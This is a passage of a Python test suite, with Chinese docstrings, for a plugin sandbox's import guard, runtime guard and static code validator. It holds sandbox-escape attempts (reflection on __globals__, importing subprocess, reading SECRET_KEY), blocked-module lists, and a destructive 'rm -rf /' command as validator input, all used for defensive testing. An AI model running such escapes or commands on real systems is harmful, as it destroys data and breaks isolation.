        func = MagicMock(return_value='result')
        result = self.sandbox.execute_safe('p1', func)
        self.assertEqual(result, 'result')

    def test_execute_safe_sync_timeout_is_bounded_and_recovers_slot_after_worker_exits(self):
        """同步超时应有界并在 worker 退出后恢复槽位。"""
        started = threading.Event()
        release = threading.Event()
        finished = threading.Event()

        def blocked_func():
            """阻塞桩：等待释放信号后返回。"""
            started.set()
            release.wait(timeout=1)
            finished.set()
            return 'released'

        self.sandbox.set_timeout('p1', 0.01)
        try:
            with self.assertRaises(self.PluginExecutionError) as raised:
                self.sandbox.execute_safe('p1', blocked_func)
            self.assertEqual(raised.exception.error_type, 'TimeoutError')
            self.assertTrue(started.is_set())
        finally:
            release.set()
        self.assertTrue(finished.wait(timeout=1))
        self.assertEqual(self.sandbox.execute_safe('p1', lambda: 'recovered'), 'recovered')

    def test_execute_safe_import_error(self):
        """ImportError 应包装为 PluginExecutionError。"""
        def bad_func():
            """抛 ImportError 的桩函数。"""
            raise ImportError('no module')
        with self.assertRaises(self.PluginExecutionError):
            self.sandbox.execute_safe('p1', bad_func)

    def test_execute_safe_general_error(self):
        """一般异常应包装为 PluginExecutionError。"""
        def bad_func():
            """抛 RuntimeError 的桩函数。"""
            raise RuntimeError('something broke')
        with self.assertRaises(self.PluginExecutionError):
            self.sandbox.execute_safe('p1', bad_func)

    def test_execute_safe_with_permissions(self):
        """携带权限执行应正常返回。"""
        func = MagicMock(return_value=42)
        result = self.sandbox.execute_safe('p1', func, permissions=['node.info'])
        self.assertEqual(result, 42)

    def test_execute_safe_blocks_legacy_pluginsdk_import(self):
        """旧版 pluginsdk 导入应被阻止。"""
        for module_name in list(sys.modules):
            if module_name == 'pluginsdk' or module_name.startswith('pluginsdk.'):
                sys.modules.pop(module_name, None)

        def import_legacy_sdk():
            """导入旧版 SDK 的桩函数。"""
            from pluginsdk.response import api_success  # noqa: F401

        with self.assertRaises(self.PluginExecutionError):
            self.sandbox.execute_safe('p1', import_legacy_sdk, permissions=[])

    def test_validate_plugin_code_blocks_legacy_pluginsdk_import(self):
        """代码校验应报告旧版 pluginsdk 导入。"""
        import tempfile
        tmpdir = tempfile.mkdtemp()
        plugin_dir = os.path.join(tmpdir, 'plugin')
        backend_dir = os.path.join(plugin_dir, 'backend')
        os.makedirs(backend_dir)
        try:
            with open(os.path.join(backend_dir, '__init__.py'), 'w', encoding='utf-8') as fh:
                fh.write('from pluginsdk.response import api_success\n')

            warnings = self.sandbox.validate_plugin_code(plugin_dir, permissions=[])

            self.assertTrue(any('pluginsdk' in warning for warning in warnings), warnings)
        finally:
            import shutil
            shutil.rmtree(tmpdir, ignore_errors=True)

    def test_execute_safe_blocks_direct_open_without_file_permission(self):
        """无文件权限时直接 open 写文件应被阻止。"""
        import tempfile
        tmpdir = tempfile.mkdtemp()
        try:
            def write_outside():
                """向数据目录外写文件的桩函数。"""
                with open(os.path.join(tmpdir, 'x.txt'), 'w') as f:
                    f.write('x')

            with self.assertRaises(self.PluginExecutionError):
                self.sandbox.execute_safe(
                    'p1',
                    write_outside,
                    permissions=[],
                    plugin_dir=os.path.join(tmpdir, 'plugin'),
                )
        finally:
            import shutil
            shutil.rmtree(tmpdir, ignore_errors=True)

    def test_execute_safe_allows_direct_open_in_data_dir_with_permission(self):
        """有文件权限时数据目录内 open 应放行。"""
        import tempfile
        tmpdir = tempfile.mkdtemp()
        plugin_dir = os.path.join(tmpdir, 'plugin')
        self.enterContext(self.settings(DATA_DIR=tmpdir))
        data_dir = os.path.join(tmpdir, 'plugin-data', 'p1')
        os.makedirs(data_dir)
        try:
            def write_data():
                """在数据目录内写读文件的桩函数。"""
                with open(os.path.join(data_dir, 'x.txt'), 'w') as f:
                    f.write('x')
                with open(os.path.join(data_dir, 'x.txt'), 'r') as f:
                    return f.read()

            result = self.sandbox.execute_safe(
                'p1',
                write_data,
                permissions=['file.read', 'file.write'],
                plugin_dir=plugin_dir,
            )
            self.assertEqual(result, 'x')
        finally:
            import shutil
            shutil.rmtree(tmpdir, ignore_errors=True)

    def test_execute_safe_allows_makedirs_in_data_dir(self):
        """数据目录内 makedirs 应放行。"""
        import tempfile
        tmpdir = tempfile.mkdtemp()
        self.enterContext(self.settings(DATA_DIR=tmpdir))
        os.makedirs(os.path.join(tmpdir, 'plugin-data'))
        plugin_dir = os.path.join(tmpdir, 'plugin')
        try:
            os.makedirs(plugin_dir)

            def create_data_subdir():
                """在数据目录内创建子目录的桩函数。"""
                target = os.path.join(tmpdir, 'plugin-data', 'p1', 'images')
                os.makedirs(target, exist_ok=True)
                return os.path.isdir(target)

            result = self.sandbox.execute_safe(
                'p1',
                create_data_subdir,
                permissions=['file.write'],
                plugin_dir=plugin_dir,
            )
            self.assertTrue(result)
        finally:
            import shutil
            shutil.rmtree(tmpdir, ignore_errors=True)

    def test_execute_safe_blocks_write_in_plugin_install_dir(self):
        """插件安装目录内写入应被阻止。"""
        import tempfile
        tmpdir = tempfile.mkdtemp()
        plugin_dir = os.path.join(tmpdir, 'plugin')
        try:
            os.makedirs(plugin_dir)

            def write_manifest_dir():
                """向插件安装目录写文件的桩函数。"""
                with open(os.path.join(plugin_dir, 'owned.txt'), 'w') as f:
                    f.write('owned')

            with self.assertRaises(self.PluginExecutionError):
                self.sandbox.execute_safe(
                    'p1',
                    write_manifest_dir,
                    permissions=['file.write'],
                    plugin_dir=plugin_dir,
                )
            self.assertFalse(os.path.exists(os.path.join(plugin_dir, 'owned.txt')))
        finally:
            import shutil
            shutil.rmtree(tmpdir, ignore_errors=True)

    def test_execute_safe_blocks_pathlib_write_without_file_permission(self):
        """无文件权限时 pathlib 写文件应被阻止。"""
        import tempfile
        from pathlib import Path
        tmpdir = tempfile.mkdtemp()
        try:
            def write_outside():
                """用 pathlib 向目录外写文件的桩函数。"""
                Path(tmpdir, 'x.txt').write_text('x')

            with self.assertRaises(self.PluginExecutionError):
                self.sandbox.execute_safe(
                    'p1',
                    write_outside,
                    permissions=[],
                    plugin_dir=os.path.join(tmpdir, 'plugin'),
                )
        finally:
            import shutil
            shutil.rmtree(tmpdir, ignore_errors=True)

    def test_execute_safe_allows_pathlib_data_dir_with_permission(self):
        """有文件权限时 pathlib 数据目录写读应放行。"""
        import tempfile
        from pathlib import Path
        tmpdir = tempfile.mkdtemp()
        plugin_dir = os.path.join(tmpdir, 'plugin')
        self.enterContext(self.settings(DATA_DIR=tmpdir))
        data_dir = os.path.join(tmpdir, 'plugin-data', 'p1')
        os.makedirs(data_dir)
        try:
            def write_data():
                """用 pathlib 在数据目录内写读文件的桩函数。"""
                path = Path(data_dir, 'x.txt')
                path.write_text('x')
                return path.read_text()

            result = self.sandbox.execute_safe(
                'p1',
                write_data,
                permissions=['file.read', 'file.write'],
                plugin_dir=plugin_dir,
            )
            self.assertEqual(result, 'x')
        finally:
            import shutil
            shutil.rmtree(tmpdir, ignore_errors=True)

    def test_execute_safe_blocks_importing_already_loaded_dangerous_module(self):
        """导入已加载的危险模块应被阻止。"""
        def import_loaded_subprocess():
            """导入 subprocess 的桩函数。"""
            __import__('subprocess')

        with self.assertRaises(self.PluginExecutionError):
            self.sandbox.execute_safe('p1', import_loaded_subprocess, permissions=[])

    def test_execute_safe_blocks_plugin_core_internal_import_escape(self):
        """插件导入宿主 core 内部模块应被阻止。"""
        namespace = {'__name__': 'plugins.p1.backend'}
        exec(
            'def import_plugin_sandbox():\n'
            '    from apps.plugin.core import sandbox\n'
            '    return sandbox.sys.modules\n',
            namespace,
        )
        import_plugin_sandbox = namespace['import_plugin_sandbox']

        with self.assertRaises(self.PluginExecutionError):
            self.sandbox.execute_safe('p1', import_plugin_sandbox, permissions=[])

    def test_execute_safe_blocks_private_base_import_escape(self):
        """插件导入 base 私有符号应被阻止。"""
        namespace = {'__name__': 'plugins.p1.backend'}
        exec(
            'def import_private_base_symbol():\n'
            '    from apps.plugin.base import _is_path_inside\n'
            '    return _is_path_inside\n',
            namespace,
        )
        import_private_base_symbol = namespace['import_private_base_symbol']

        with self.assertRaises(self.PluginExecutionError):
            self.sandbox.execute_safe('p1', import_private_base_symbol, permissions=['file.read'])

    def test_execute_safe_blocks_base_module_import_escape(self):
        """插件导入 base 模块应被阻止。"""
        namespace = {'__name__': 'plugins.p1.backend'}
        exec(
            'def import_base_module():\n'
            '    import apps.plugin.base as base\n'
            '    return base.BasePlugin\n',
            namespace,
        )
        import_base_module = namespace['import_base_module']

        with self.assertRaises(self.PluginExecutionError):
            self.sandbox.execute_safe('p1', import_base_module, permissions=[])

    def test_execute_safe_blocks_from_plugin_import_base_escape(self):
        """插件经包导入 base 模块应被阻止。"""
        namespace = {'__name__': 'plugins.p1.backend'}
        exec(
            'def import_base_from_package():\n'
            '    from apps.plugin import base\n'
            '    return base.BasePlugin\n',
            namespace,
        )
        import_base_from_package = namespace['import_base_from_package']

        with self.assertRaises(self.PluginExecutionError):
            self.sandbox.execute_safe('p1', import_base_from_package, permissions=[])

    def test_execute_safe_blocks_defaults_reflection_escape(self):
        """__defaults__ 反射逃逸应被阻止。"""
        def reflect_defaults():
            """读取自身 __defaults__ 的桩函数。"""
            return getattr(reflect_defaults, '__defaults__')

        with self.assertRaises(self.PluginExecutionError):
            self.sandbox.execute_safe('p1', reflect_defaults, permissions=[])

    def test_runtime_guard_allows_platform_internal_exec_in_trusted_scope(self):
        """可信作用域内平台内部 exec 应放行。"""
        from src.apps.plugin.core.sandbox import runtime_guard, trusted_internal_imports

        namespace = {}
        with runtime_guard(), trusted_internal_imports():
            exec('value = 7', namespace)

        self.assertEqual(namespace['value'], 7)

    def test_runtime_guard_does_not_leak_to_other_thread(self):
        """运行时守卫不得泄漏到其他线程。"""
        from src.apps.plugin.core.sandbox import runtime_guard
        import threading

        started = threading.Event()
        release = threading.Event()
        result = {}
        errors = []

        def sandboxed_worker():
            """在守卫内等待释放信号的工作线程桩。"""
            with runtime_guard():
                started.set()
                release.wait(timeout=5)

        thread = threading.Thread(target=sandboxed_worker)
        thread.start()
        try:
            self.assertTrue(started.wait(timeout=5))
            result['value'] = eval('1 + 1')
        except Exception as exc:
            errors.append(exc)
        finally:
            release.set()
            thread.join(timeout=5)

        self.assertFalse(thread.is_alive())
        self.assertFalse(errors, msg=str(errors[0]) if errors else '')
        self.assertEqual(result.get('value'), 2)

    def test_runtime_guard_propagates_context_to_spawned_threads(self):
        """运行时守卫应传播到派生线程。"""
        import threading

        errors = []

        def spawn_thread_eval():
            """派生线程执行 eval 的桩函数。"""
            def worker():
                """子线程工作函数：eval 应被拒绝。"""
                try:
                    eval('1 + 1')
                except Exception as exc:
                    errors.append(exc)

            thread = threading.Thread(target=worker)
            thread.start()
            thread.join(timeout=5)

        self.sandbox.execute_safe('p1', spawn_thread_eval, permissions=[])

        self.assertEqual(len(errors), 1)
        self.assertIsInstance(errors[0], PermissionError)
        self.assertIn('插件 p1', str(errors[0]))

    def test_runtime_guard_allows_authorized_dependency_import_time_eval(self):
        """已声明 package.import 的第三方依赖可执行导入期内部 eval。"""
        from src.apps.plugin.core.sandbox import _third_party_caller

        def dependency_import() -> int:
            """模拟已授权依赖导入栈内的 eval 调用。"""
            token = _third_party_caller.set(True)
            try:
                return eval('1 + 1')
            finally:
                _third_party_caller.reset(token)

        result = self.sandbox.execute_safe(
            'p1',
            dependency_import,
            permissions=['package.import'],
        )

        self.assertEqual(result, 2)

    def test_runtime_guard_blocks_dependency_eval_without_permission(self):
        """未声明 package.import 时第三方导入栈仍不得调用 eval。"""
        from src.apps.plugin.core.sandbox import _third_party_caller

        def dependency_import() -> int:
            """模拟未授权依赖导入栈内的 eval 调用。"""
            token = _third_party_caller.set(True)
            try:
                return eval('1 + 1')
            finally:
                _third_party_caller.reset(token)

        with self.assertRaises(self.PluginExecutionError):
            self.sandbox.execute_safe('p1', dependency_import, permissions=[])

    def test_runtime_guard_allows_authorized_dependency_import_reflection(self):
        """已授权第三方依赖导入期可使用其内部反射实现。"""
        from src.apps.plugin.core.sandbox import _third_party_caller

        def dependency_import() -> tuple[bool, bool]:
            """模拟已授权依赖导入栈内的反射调用。"""
            token = _third_party_caller.set(True)
            try:
                namespace = globals()
                defaults = getattr(dependency_import, '__defaults__')
                return isinstance(namespace, dict), defaults is None
            finally:
                _third_party_caller.reset(token)

        result = self.sandbox.execute_safe(
            'p1',
            dependency_import,
            permissions=['package.import'],
        )

        self.assertEqual(result, (True, True))

    def test_runtime_guard_allows_dependency_module_globals_without_import_token(self) -> None:
        """第三方模块执行期间即使导入令牌已回退，也应读取自己的 globals。"""
        namespace = {
            '__name__': 'numpy.fake_dependency',
            'sentinel': object(),
        }
        exec(
            'def dependency_globals():\n'
            '    return globals().get("sentinel") is sentinel\n',
            namespace,
        )

        result = self.sandbox.execute_safe(
            'p1',
            namespace['dependency_globals'],
            permissions=['package.import'],
        )

        self.assertTrue(result)

    def test_execute_safe_allows_trusted_internal_reflection(self):
        """可信作用域内平台反射应放行。"""
        from src.apps.plugin.core.sandbox import trusted_internal_imports

        def platform_helper():
            """平台反射助手：读取 globals 与 dir。"""
            with trusted_internal_imports():
                return {
                    'globals': getattr(platform_helper, '__globals__'),
                    'dir': dir(platform_helper),
                }

        result = self.sandbox.execute_safe('p1', platform_helper, permissions=[])
        self.assertIsInstance(result['globals'], dict)
        self.assertIn('__call__', result['dir'])

    def test_execute_safe_blocks_plugin_reflection_inside_trusted_scope(self):
        """可信作用域内插件代码反射仍应被阻止。"""
        from src.apps.plugin.core.sandbox import trusted_internal_imports
        namespace = {'__name__': 'plugins.p1.backend', 'trusted_internal_imports': trusted_internal_imports}
        exec(
            'def plugin_callback():\n'
            '    return globals()\n',
            namespace,
        )
        plugin_callback = namespace['plugin_callback']

        def platform_helper():
            """平台助手：在可信作用域内调用插件回调。"""
            with trusted_internal_imports():
                return plugin_callback()

        with self.assertRaises(self.PluginExecutionError):
            self.sandbox.execute_safe('p1', platform_helper, permissions=[])

    def test_execute_safe_blocks_plugin_private_attr_inside_trusted_scope(self):
        """可信作用域内插件访问私有属性应被阻止。"""
        from src.apps.plugin.core.sandbox import trusted_internal_imports
        namespace = {'__name__': 'plugins.p1.backend', 'trusted_internal_imports': trusted_internal_imports}
        exec(
            'def plugin_callback():\n'
            '    return getattr(plugin_callback, "__globals__")\n',
            namespace,
        )
        plugin_callback = namespace['plugin_callback']

        def platform_helper():
            """平台助手：在可信作用域内调用插件回调。"""
            with trusted_internal_imports():
                return plugin_callback()

        with self.assertRaises(self.PluginExecutionError):
            self.sandbox.execute_safe('p1', platform_helper, permissions=[])

    def test_execute_safe_blocks_indirect_sensitive_import_without_trusted_scope(self):
        """无 trusted 作用域时间接敏感导入应被阻止。"""
        namespace = {'__name__': 'plugins.p1.backend'}
        exec(
            'def indirect_sensitive_import():\n'
            '    return __import__("src.apps.plugin.models", fromlist=["Plugin"]).Plugin\n',
            namespace,
        )
        indirect_sensitive_import = namespace['indirect_sensitive_import']

        with self.assertRaises(self.PluginExecutionError):
            self.sandbox.execute_safe(
                'p1',
                indirect_sensitive_import,
                permissions=['setting.define', 'database.write'],
            )

    def test_execute_safe_blocks_direct_core_captcha_import(self) -> None:
        """插件沙箱阻止插件代码直接导入验证码 core 注册表。"""
        namespace = {'__name__': 'plugins.p1.backend'}
        exec(
            'def direct_core_import():\n'
            '    from apps.core.captcha.registry import captcha_registry\n'
            '    return captcha_registry\n',
            namespace,
        )
        direct_core_import = namespace['direct_core_import']

        with self.assertRaises(self.PluginExecutionError):
            self.sandbox.execute_safe('p1', direct_core_import, permissions=[])

    def test_execute_safe_allows_captcha_sdk_adapter_registration(self) -> None:
        """插件可通过 SDK 服务在可信边界内注册验证码适配器。"""
        from src.apps.core.captcha.registry import captcha_registry

        captcha_registry.clear()
        self.addCleanup(captcha_registry.clear)

        namespace = {'__name__': 'plugins.p1.backend'}
        exec(
            'def register_via_sdk():\n'
            '    from src.plugin_sdk.services.captcha import register_adapter\n'
            '    return register_adapter({\n'
            '        "id": "sdk-captcha",\n'
            '        "name": "SDK Captcha",\n'
            '        "type": "traditional",\n'
            '        "enabled": True,\n'
            '        "configured": True,\n'
            '    })\n',
            namespace,
        )
        register_via_sdk = namespace['register_via_sdk']

        result = self.sandbox.execute_safe('p1', register_via_sdk, permissions=[])

        self.assertEqual(result['status'], 1)
        self.assertEqual(captcha_registry.get_provider('sdk-captcha')['id'], 'sdk-captcha')

    def test_execute_safe_blocks_plugin_models_even_with_definition_permissions(self):
        """即使有定义权限，插件导入 plugin models 也应被阻止。"""
        namespace = {'__name__': 'plugins.p1.backend'}
        exec(
            'def import_plugin_models():\n'
            '    from apps.plugin.models import PluginSettingDefinition\n'
            '    return PluginSettingDefinition\n',
            namespace,
        )
        import_plugin_models = namespace['import_plugin_models']

        with self.assertRaises(self.PluginExecutionError):
            self.sandbox.execute_safe(
                'p1',
                import_plugin_models,
                permissions=['setting.define', 'permission.define', 'audit.define', 'audit.write'],
            )

    def test_execute_safe_blocks_setting_models_with_cache_permission(self):
        """有缓存权限时导入 setting models 应被阻止。"""
        namespace = {'__name__': 'plugins.p1.backend'}
        exec(
            'def import_setting_models():\n'
            '    from apps.setting.models import Settings\n'
            '    return Settings\n',
            namespace,
        )
        import_setting_models = namespace['import_setting_models']

        with self.assertRaises(self.PluginExecutionError):
            self.sandbox.execute_safe('p1', import_setting_models, permissions=['cache.read', 'cache.write'])

    def test_execute_safe_blocks_core_orm_imports_even_with_database_permission(self):
        """有数据库权限时导入核心 ORM 应被阻止。"""
        namespace = {'__name__': 'plugins.p1.backend'}
        exec(
            'def import_core_orm():\n'
            '    from django.db import connection\n'
            '    return connection\n',
            namespace,
        )
        import_core_orm = namespace['import_core_orm']

        with self.assertRaises(self.PluginExecutionError):
            self.sandbox.execute_safe('p1', import_core_orm, permissions=['database.read', 'database.write'])

    def test_execute_safe_blocks_directory_enumeration_outside_allowed_paths(self):
        """允许路径外的目录枚举应被阻止。"""
        import tempfile
        tmpdir = tempfile.mkdtemp()
        try:
            def list_outside():
                """枚举目录外的桩函数。"""
                return os.listdir(tmpdir)

            with self.assertRaises(self.PluginExecutionError):
                self.sandbox.execute_safe(
                    'p1',
                    list_outside,
                    permissions=[],
                    plugin_dir=os.path.join(tmpdir, 'plugin'),
                )
        finally:
            import shutil
            shutil.rmtree(tmpdir, ignore_errors=True)

    def test_execute_safe_blocks_stat_outside_allowed_paths(self):
        """允许路径外的 stat 应被阻止。"""
        import tempfile
        tmpdir = tempfile.mkdtemp()
        outside = os.path.join(tmpdir, 'outside.txt')
        with open(outside, 'w') as f:
            f.write('x')
        try:
            def stat_outside():
                """stat 目录外文件的桩函数。"""
                return os.stat(outside)

            with self.assertRaises(self.PluginExecutionError):
                self.sandbox.execute_safe(
                    'p1',
                    stat_outside,
                    permissions=[],
                    plugin_dir=os.path.join(tmpdir, 'plugin'),
                )
        finally:
            import shutil
            shutil.rmtree(tmpdir, ignore_errors=True)

    def test_execute_safe_blocks_environment_access(self):
        """环境变量访问应被阻止。"""
        def read_env():
            """读取环境变量的桩函数。"""
            return os.getenv('SECRET_KEY')

        with self.assertRaises(self.PluginExecutionError):
            self.sandbox.execute_safe('p1', read_env, permissions=[])

    def test_execute_safe_blocks_dynamic_getattr_reflection_escape(self):
        """动态拼接属性名的反射逃逸应被阻止。"""
        def reflect_globals():
            """拼接属性名反射的桩函数。"""
            attr = '__' + 'globals__'
            return getattr(reflect_globals, attr)

        with self.assertRaises(self.PluginExecutionError):
            self.sandbox.execute_safe('p1', reflect_globals, permissions=[])

    def test_execute_safe_blocks_globals_builtin(self):
        """globals() 内建函数应被阻止。"""
        def read_globals():
            """读取 globals 的桩函数。"""
            return globals()

        with self.assertRaises(self.PluginExecutionError):
            self.sandbox.execute_safe('p1', read_globals, permissions=[])

    def test_execute_safe_async_sync_func(self):
        """异步执行同步函数应返回结果。"""
        func = MagicMock(return_value='sync_result')
        result = asyncio.run(self.sandbox.execute_safe_async('p1', func))
        self.assertEqual(result, 'sync_result')

    def test_execute_safe_async_async_func(self):
        """异步执行协程应返回结果。"""
        async def async_func():
            """返回异步结果的桩协程。"""
            return 'async_result'
        result = asyncio.run(self.sandbox.execute_safe_async('p1', async_func))
        self.assertEqual(result, 'async_result')

    def test_execute_safe_async_timeout(self):
        """异步超时应抛 PluginExecutionError。"""
        async def slow_func():
            """长时间睡眠的桩协程。"""
            await asyncio.sleep(100)
        self.sandbox.set_timeout('p1', 0.01)
        with self.assertRaises(self.PluginExecutionError):
            asyncio.run(self.sandbox.execute_safe_async('p1', slow_func))

    def test_execute_safe_async_import_error(self):
        """异步 ImportError 应包装抛出。"""
        async def bad_func():
            """抛 ImportError 的桩协程。"""
            raise ImportError('blocked')
        with self.assertRaises(self.PluginExecutionError):
            asyncio.run(self.sandbox.execute_safe_async('p1', bad_func))

    def test_execute_safe_async_blocks_background_task_creation(self):
        """异步执行中创建后台任务应被阻止。"""
        async def spawn_task():
            """创建后台任务的桩协程。"""
            coro = asyncio.sleep(0)
            try:
                return asyncio.create_task(coro)
            finally:
                coro.close()

        with self.assertRaises(self.PluginExecutionError):
            asyncio.run(self.sandbox.execute_safe_async('p1', spawn_task))

    def test_set_timeout(self):
        """设置超时应记录到插件超时表。"""
        self.sandbox.set_timeout('p1', 60)
        self.assertEqual(self.sandbox._execution_timeouts['p1'], 60)

    def test_validate_plugin_code_no_backend(self):
        """无 backend 目录时校验应返回空。"""
        with patch('os.path.isdir', return_value=False):
            warnings = self.sandbox.validate_plugin_code('/tmp/plugin')
            self.assertEqual(warnings, [])

    def test_validate_plugin_code_clean(self):
        """干净代码校验应无警告。"""
        with patch('os.path.isdir', return_value=True), \
             patch('os.walk', return_value=[('/tmp/backend', [], ['clean.py'])]), \
             patch('builtins.open', mock_open(read_data='x = 1')):
            self.assertEqual(self.sandbox.validate_plugin_code('/tmp/plugin'), [])

    def test_validate_plugin_code_with_warnings(self):
        """禁止模块导入应产生警告。"""
        with patch('os.path.isdir', return_value=True), \
             patch('os.walk', return_value=[('/tmp/backend', [], ['bad.py'])]), \
             patch('builtins.open', mock_open(read_data='import socket')):
            warnings = self.sandbox.validate_plugin_code('/tmp/plugin')
            self.assertEqual(warnings, ['/tmp/backend/bad.py: 导入被禁止的模块: socket'])

    def test_compile_restricted_code_fallback(self):
        """受限编译不可用时应回退普通编译。"""
        with patch('src.apps.plugin.core.sandbox.RESTRICTED_PYTHON_AVAILABLE', False):
            code = self.sandbox.compile_restricted_code('x = 1')
            self.assertIsNotNone(code)

    def test_plugin_execution_error(self):
        """PluginExecutionError 应携带插件、消息与类型并可序列化。"""
        err = self.PluginExecutionError('p1', 'test error', 'RuntimeError')
        self.assertEqual(err.plugin_id, 'p1')
        self.assertEqual(err.message, 'test error')
        self.assertEqual(err.error_type, 'RuntimeError')
        self.assertEqual(err.to_dict()['message'], 'test error')
        self.assertIn('p1', str(err))


class ASTValidatorTests(BaseTestCase):
    """ASTValidator 静态校验测试：禁止模块、危险函数与反射属性。"""

    def test_validate_clean_code(self):
        """干净代码应无警告。"""
        from src.apps.plugin.core.sandbox import ASTValidator
        warnings = ASTValidator.validate('x = 1\nprint(x)')
        self.assertEqual(warnings, [])

    def test_validate_blocked_import(self):
        """禁止模块导入应产生警告。"""
        from src.apps.plugin.core.sandbox import ASTValidator
        warnings = ASTValidator.validate('import subprocess', 'test.py')
        self.assertTrue(any('subprocess' in w for w in warnings))

    def test_validate_blocked_from_import(self):
        """禁止模块 from 导入应产生警告。"""
        from src.apps.plugin.core.sandbox import ASTValidator
        warnings = ASTValidator.validate('from socket import connect', 'test.py')
        self.assertTrue(any('socket' in w for w in warnings))

    def test_validate_blocked_os_function(self):
        """os.system 等危险函数应产生警告。"""
        from src.apps.plugin.core.sandbox import ASTValidator
        warnings = ASTValidator.validate('os.system("rm -rf /")', 'test.py')
        self.assertTrue(any('system' in w for w in warnings))

    def test_validate_blocked_os_function_through_alias(self):
        """经别名导入的 os 危险函数应产生警告。"""
        from src.apps.plugin.core.sandbox import ASTValidator
        warnings = ASTValidator.validate('import os as operating_system\noperating_system.wait()', 'test.py')
        self.assertTrue(any('wait' in w for w in warnings))

    def test_validate_blocked_os_function_from_import(self):
        """from 导入别名的 os 危险函数应产生警告。"""
        from src.apps.plugin.core.sandbox import ASTValidator
        warnings = ASTValidator.validate('from os import wait as wait_for_child\nwait_for_child()', 'test.py')
        self.assertTrue(any('wait_for_child' in w for w in warnings))

    def test_validate_allows_non_os_wait_calls(self):
        """非 os 的 wait 调用应放行。"""
        from src.apps.plugin.core.sandbox import ASTValidator
        warnings = ASTValidator.validate(
            'event.wait()\n'
            'self._abort_event.wait()\n'
            'asyncio.wait({approval_task, abort_task})\n',
            'test.py',
        )
        self.assertEqual(warnings, [])

    def test_validate_blocked_reflection_attribute(self):
        """反射属性访问应产生警告。"""
        from src.apps.plugin.core.sandbox import ASTValidator
        warnings = ASTValidator.validate('x.__class__.__mro__', 'test.py')
        self.assertTrue(any('__class__' in w or '__mro__' in w for w in warnings))

    def test_validate_blocked_reflection_function(self):
        """反射函数调用应产生警告。"""
        from src.apps.plugin.core.sandbox import ASTValidator
        warnings = ASTValidator.validate('getattr(obj, "__globals__")', 'test.py')
        self.assertTrue(any('getattr' in w for w in warnings))

    def test_validate_allows_normal_getattr(self):
        """普通 getattr 调用应放行。"""
        from src.apps.plugin.core.sandbox import ASTValidator
        warnings = ASTValidator.validate('user_id = getattr(request, "user_id", None)', 'test.py')
        self.assertEqual(warnings, [])

    def test_validate_syntax_error(self):
        """语法错误应产生警告。"""
        from src.apps.plugin.core.sandbox import ASTValidator
        warnings = ASTValidator.validate('def foo(:', 'test.py')
        self.assertTrue(any('语法错误' in w for w in warnings))

    def test_validate_custom_blocked_modules(self):
        """自定义禁止模块应产生警告。"""
        from src.apps.plugin.core.sandbox import ASTValidator
        warnings = ASTValidator.validate('import mymodule', 'test.py', blocked_modules={'mymodule'})
        self.assertTrue(any('mymodule' in w for w in warnings))


class ImportGuardTests(BaseTestCase):
    """导入守卫测试：插件上下文、导入过滤器与第三方导入策略。"""

    def test_enter_exit_context(self):
        """进入/退出插件上下文应正确设置与清理。"""
        from src.apps.plugin.core.sandbox import enter_plugin_context, exit_plugin_context, _plugin_context
        enter_plugin_context('p1', ['node.info'])
        ctx = _plugin_context.get()
        self.assertEqual(ctx['plugin_id'], 'p1')
        exit_plugin_context()
        self.assertIsNone(_plugin_context.get())

    def test_import_finder_no_context(self):
        """无插件上下文时导入过滤器应放行。"""
        from src.apps.plugin.core.sandbox import _PluginImportFinder, _plugin_context
        _plugin_context.set(None)
        finder = _PluginImportFinder()
        result = finder.find_spec('subprocess', None, None)
        self.assertIsNone(result)

    def test_import_finder_blocks_module(self):
        """无权限时禁止模块导入应抛 ImportError。"""
        from src.apps.plugin.core.sandbox import _PluginImportFinder, enter_plugin_context, exit_plugin_context
        enter_plugin_context('p1', [])
        try:
            finder = _PluginImportFinder()
            with self.assertRaises(ImportError):
                finder.find_spec('subprocess', None, None)
        finally:
            exit_plugin_context()

    def test_import_finder_allows_safe_module(self):
        """安全模块导入应放行。"""
        from src.apps.plugin.core.sandbox import _PluginImportFinder, enter_plugin_context, exit_plugin_context
        enter_plugin_context('p1', ['network.access'])
        try:
            finder = _PluginImportFinder()
            result = finder.find_spec('json', None, None)
            self.assertIsNone(result)
        finally:
            exit_plugin_context()

    def test_import_finder_blocks_restricted_internal(self):
        """受限内部模块导入应被阻止。"""
        from src.apps.plugin.core.sandbox import _PluginImportFinder, enter_plugin_context, exit_plugin_context
        enter_plugin_context('p1', [])
        try:
            finder = _PluginImportFinder()
            with self.assertRaises(ImportError):
                finder.find_spec('src.apps.secret_module', None, None)
        finally:
            exit_plugin_context()

    def test_import_finder_blocks_database_without_permission(self):
        """无权限时数据库模型导入应被阻止。"""
        from src.apps.plugin.core.sandbox import _PluginImportFinder, enter_plugin_context, exit_plugin_context
        enter_plugin_context('p1', [])
        try:
            finder = _PluginImportFinder()
            with self.assertRaises(ImportError):
                finder.find_spec('src.apps.user_manager.models', None, None)
        finally:
            exit_plugin_context()

    def test_import_finder_blocks_database_even_with_permission(self):
        """有数据库权限时核心模型导入仍应被阻止。"""
        from src.apps.plugin.core.sandbox import _PluginImportFinder, enter_plugin_context, exit_plugin_context
        enter_plugin_context('p1', ['database.read'])
        try:
            finder = _PluginImportFinder()
            with self.assertRaises(ImportError):
                finder.find_spec('src.apps.user_manager.models', None, None)
        finally:
            exit_plugin_context()

    def test_direct_plugin_import_policy_blocks_sensitive_internal_modules(self):
        """直接导入策略应阻止敏感内部模块。"""
        from src.apps.plugin.core.sandbox import _assert_module_import_allowed
        for module_name in (
            'django.db',
            'django.apps',
            'src.apps.plugin.models',
            'src.apps.plugin.core.definitions',
            'src.apps.setting.models',
            'src.apps.permission_manager.models',
            'src.apps.audit.models',
        ):
            with self.assertRaises(ImportError):
                _assert_module_import_allowed(
                    module_name,
                    'p1',
                    ['database.read', 'database.write', 'setting.define', 'permission.define', 'audit.define'],
                )

    def test_import_finder_allows_platform_internal_sensitive_imports(self):
        """平台可信作用域内敏感导入应放行。"""
        from src.apps.plugin.core.sandbox import _PluginImportFinder, enter_plugin_context, exit_plugin_context
        enter_plugin_context('p1', ['database.read', 'database.write'])
        try:
            finder = _PluginImportFinder()
            with self.assertRaises(ImportError):
                finder.find_spec('django.db', None, None)
            with self.assertRaises(ImportError):
                finder.find_spec('src.apps.plugin.models', None, None)
            from src.apps.plugin.core.sandbox import trusted_internal_imports
            with trusted_internal_imports():
                self.assertIsNone(finder.find_spec('django.db', None, None))
                self.assertIsNone(finder.find_spec('src.apps.plugin.models', None, None))
        finally:
            exit_plugin_context()

    def test_import_finder_blocks_plugin_core_import(self):
        """插件导入自身 core 模块应被阻止。"""
